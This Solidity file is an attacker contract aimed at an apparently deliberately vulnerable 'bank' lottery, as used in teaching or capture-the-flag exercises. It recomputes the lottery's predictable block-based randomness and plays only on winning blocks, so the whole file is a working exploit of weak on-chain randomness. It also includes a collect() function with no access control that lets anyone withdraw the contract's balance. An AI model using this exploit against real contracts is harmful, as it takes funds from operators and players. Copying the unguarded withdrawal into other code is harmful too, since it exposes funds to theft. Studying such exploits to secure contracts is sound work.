// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerableBank {
    function playLottery() external payable;
}

contract LotteryAttacker {
    IVulnerableBank public immutable bank;

    constructor(address _bank) {
        bank = IVulnerableBank(_bank);
    }

    function attack() external payable {
        // Reproduce the exact same computation as playLottery(),
        // using this contract's own address as msg.sender would be
        // inside the bank's call.
        uint256 rand = uint256(
            keccak256(abi.encodePacked(block.timestamp, block.prevrandao, address(this)))
        ) % 10;

        require(rand == 0, "Not a winning block, abort before spending ETH");

        bank.playLottery{value: msg.value}();
    }

    receive() external payable {}

    function collect(address payable to) external {
        to.transfer(address(this).balance);
    }
}